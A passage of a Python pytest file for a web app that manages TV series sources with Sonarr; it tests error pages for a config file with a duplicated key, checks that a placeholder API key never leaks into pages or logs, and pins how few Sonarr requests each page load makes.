    # a real server logs what nothing handled, rather than raising it at the caller
    client.application.testing = False

    with caplog.at_level("INFO"):
        resp = client.post(url, data=data)
    body = html.unescape(" ".join(resp.get_data(as_text=True).split()))

    assert resp.status_code == 400
    assert "a key that appears twice at line 10, column 1" in body
    assert "NEWSECRETAPIKEY" not in body
    assert "NEWSECRETAPIKEY" not in caplog.text
    assert config_path.read_text(encoding="utf-8") == _TWO_SONARR_BLOCKS


def _refusal_page(client, monkeypatch, url) -> str:
    """`url` as the page config.yml drawn with no page able to read it, the
    other refusal: to tell the one that only stops edits apart from."""
    def refuse(path):
        raise SystemExit("series 1 has no sources")

    with monkeypatch.context() as m:
        m.setattr(web_module, "Config", types.SimpleNamespace(load=refuse))
        return client.get(url).get_data(as_text=True)


def _heading_and_body(page: str) -> tuple[str, str]:
    return (re.search(r"<h1>(.*?)</h1>", page, re.S).group(1),
            re.search(r'<div class="empty">(.*?)</div>', page, re.S).group(1))


def test_the_edit_form_over_a_key_written_twice_says_which_line_and_nothing_else(web_client,
                                                                                 caplog,
                                                                                 monkeypatch):
    """The form is filled in from the entry as ruamel reads it, so it can't
    open, and a save from it couldn't be written anyway. The pages that only
    read config.yml still work, and this one says so."""
    import html

    client, config_path, _ = web_client
    config_path.write_text(_TWO_SONARR_BLOCKS, encoding="utf-8")
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    client.application.testing = False

    with caplog.at_level("INFO"):
        resp = client.get("/series/1/edit")
    body = html.unescape(" ".join(resp.get_data(as_text=True).split()))

    assert resp.status_code == 500
    assert "a key that appears twice at line 10, column 1" in _error(resp.get_data(as_text=True))
    # not the page for a config.yml nothing can read...
    unusable = _heading_and_body(_refusal_page(client, monkeypatch, "/series/1/edit"))
    heading, _ = _heading_and_body(resp.get_data(as_text=True))
    assert heading != unusable[0]
    # ...because the pages that only read it do still work
    assert client.get("/").status_code == 200
    assert "NEWSECRETAPIKEY" not in body
    assert "NEWSECRETAPIKEY" not in caplog.text


def test_the_add_form_over_a_key_written_twice_refuses_up_front_like_the_edit_form(
        web_client, caplog, monkeypatch):
    """No save from it can be written, and it used to find that out last: it
    opened, and a save listed every source and probed its videos, and could
    stop on a playback warning, all for a file the write was always going to
    refuse."""
    import html

    client, config_path, _ = web_client
    config_path.write_text(_TWO_SONARR_BLOCKS, encoding="utf-8")
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]
    client.application.testing = False

    with caplog.at_level("INFO"):
        resp = client.get("/series/2")
    body = html.unescape(" ".join(resp.get_data(as_text=True).split()))

    assert resp.status_code == 500
    assert "a key that appears twice at line 10, column 1" in _error(resp.get_data(as_text=True))
    # the same page the edit form draws over it, and not the unusable-config one
    edit = _heading_and_body(client.get("/series/1/edit").get_data(as_text=True))
    assert _heading_and_body(resp.get_data(as_text=True)) == edit
    assert edit != _heading_and_body(_refusal_page(client, monkeypatch, "/series/2"))
    assert client.get("/").status_code == 200
    assert "NEWSECRETAPIKEY" not in body and "NEWSECRETAPIKEY" not in caplog.text


@pytest.mark.parametrize("url", ["/series/2", "/series/1/edit"], ids=["add", "edit"])
def test_a_save_over_a_key_written_twice_lists_nothing_and_probes_nothing(web_client, url):
    """A form already open when the key went in twice. Its save says what
    the write would have said, before a single listing or probe."""
    import html

    client, config_path, _ = web_client
    config_path.write_text(_TWO_SONARR_BLOCKS, encoding="utf-8")
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "monitored": True},
                          {"tvdbId": 2, "title": "Missing Show", "monitored": True}]

    resp = client.post(url, data={"source_count": "1", "s1_type": "iview", "s1_value": "x"})
    body = html.unescape(" ".join(resp.get_data(as_text=True).split()))

    assert resp.status_code == 400
    assert "a key that appears twice at line 10, column 1" in body
    assert _FakeCheck.calls == [], "listed a source for a save that can't be written"
    assert config_path.read_text(encoding="utf-8") == _TWO_SONARR_BLOCKS


# ── what a page load costs Sonarr ────────────────────────────────────────────
#
# The Cutoff Unmet column is the reason this section exists. It can only be
# asked for library-wide, and that one query took Sonarr 29 of the 31 seconds a
# /manage load cost on an instance of a few hundred series — for a column on
# eighteen rows. The fetch loop asks it now and leaves the answer in a cache
# (cutoffcache.py), so what these pin is that the page doesn't ask, and that it
# says so plainly when the loop hasn't answered yet.


def _tracked_hint(body: str) -> str:
    """The hint at the top of the Track shows from Sonarr region."""
    return re.search(r'id="tracked".*?<p class="hint">(.*?)</p>', body, re.S).group(1)


def test_the_page_never_asks_sonarr_for_the_cutoff_counts(web_client, tmp_path, monkeypatch):
    """The whole point of the cache. A call here is 29 seconds in front of
    every reader of this page."""
    client, _, _ = web_client
    _in_sonarr(1, 331757)
    _cutoff_cache(tmp_path, {331857: 4})
    _manage_state(tmp_path / "manage.json",
                  candidates=[_alternate(key="bluey", title="Bluey", platform="iview",
                                         tvdb_id=331757)])

    def never(self):
        raise AssertionError("a page load asked Sonarr for the cutoff counts")

    monkeypatch.setattr(_FakeSonarr, "cutoff_unmet_counts", never)

    body = client.get("/manage").get_data(as_text=True)

    assert _cells(body, "Bluey")[4] == "4"


def test_with_no_cache_yet_the_cutoff_column_says_not_asked(web_client, tmp_path):
    """A fresh install, or a stopped fetch-loop container. An em dash per row —
    the same mark this table already draws for a count nobody could ask for —
    and never a zero, which is a real answer about a series."""
    client, _, _ = web_client
    _in_sonarr(1, 331757)
    _FakeSonarr.progress_by_series_id = {331857: {"present": 3, "missing": 12, "total": 15}}
    _manage_state(tmp_path / "manage.json",
                  candidates=[_alternate(key="bluey", title="Bluey", platform="iview",
                                         tvdb_id=331757)])

    body = client.get("/manage").get_data(as_text=True)

    assert _cells(body, "Bluey")[3:5] == ["12", "&mdash;"]
    # and the region's hint gives no age for an answer that hasn't come
    assert "<time" not in _tracked_hint(body)


def test_the_cutoff_column_says_how_old_it_is(web_client, tmp_path):
    """One of these two columns is asked fresh and the other can be a cycle
    old. A reader comparing them against Sonarr's own screen is owed which."""
    client, _, _ = web_client
    _in_sonarr(1, 331757)
    _cutoff_cache(tmp_path, {331857: 4})
    _manage_state(tmp_path / "manage.json",
                  candidates=[_alternate(key="bluey", title="Bluey", platform="iview",
                                         tvdb_id=331757)])

    body = client.get("/manage").get_data(as_text=True)

    # the region's hint says how old the cache is, relatively
    said = re.search(r'<time class="rel" datetime="([^"]+)"[^>]*>(.*?)</time>', _tracked_hint(body))
    assert said and said.group(2) == web_module.ago(said.group(1))


def test_the_index_asks_for_the_library_once(web_client):
    """Every row needs Sonarr's record for its series, and the library is the
    biggest response Sonarr sends this project. Asking per row meant forty
    fetches of the same list to answer forty questions about it — 5.8 seconds
    of the page. See sonarr.Sonarr.all_series."""
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7,
                           "monitored": True}]
    asked = []
    real = _FakeSonarr.all_series
    _FakeSonarr.all_series = lambda self: asked.append(1) or real(self)
    try:
        assert client.get("/").status_code == 200
    finally:
        _FakeSonarr.all_series = real

    assert len(asked) == 1


def test_the_index_asks_for_every_rows_counts_in_one_batch(web_client):
    """The other half of the index fix, and the half nothing pinned: deleting
    the batch leaves _series_row's per-row fallback, which silently restores
    one episode request per series — the storm that made this page take 5.8
    seconds — with the whole suite still green.

    So this counts calls rather than requests: one progress_many for the page,
    and no per-row progress() at all."""
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7,
                           "monitored": True}]
    calls = {"batch": 0, "single": 0}
    real_many, real_one = _FakeSonarr.progress_many, _FakeSonarr.progress
    _FakeSonarr.progress_many = lambda self, jobs, workers=8: (
        calls.__setitem__("batch", calls["batch"] + 1) or real_many(self, jobs, workers))
    _FakeSonarr.progress = lambda self, sid, seasons=None, seasons_from=None, ignore_air_date=False, ended=False: (
        calls.__setitem__("single", calls["single"] + 1) or real_one(self, sid, seasons, seasons_from, ignore_air_date, ended))
    try:
        assert client.get("/").status_code == 200
    finally:
        _FakeSonarr.progress_many, _FakeSonarr.progress = real_many, real_one

    assert calls["batch"] == 1
    # the fake's progress_many answers through progress(), once per job, which
    # is one call for the one tracked series — never a second one per row
    assert calls["single"] == 1


def test_an_arrivals_row_with_no_key_does_not_take_the_page_down(web_client, tmp_path):
    """.manage.json is hand-editable, so the arrivals group can hold a row
    with no `key`. rows_in drops it (see test_manage_keyless_rows), so the New
    pills are marked from the good rows alone. Indexing it directly to mark
    them would make one bad row a 500 on the whole page — and on
    /manage/rows with it."""
    client, _, _ = web_client
    good = _addable("bluey", "Bluey")
    _manage_state(tmp_path / "manage.json",
                  arrivals=[{"platform": "iview", "title": "no key at all"}, good],
                  absent=[good])

    body = _drawn(client)

    assert _shown(body) == ["Bluey"]
    assert client.get("/manage/rows").status_code == 200
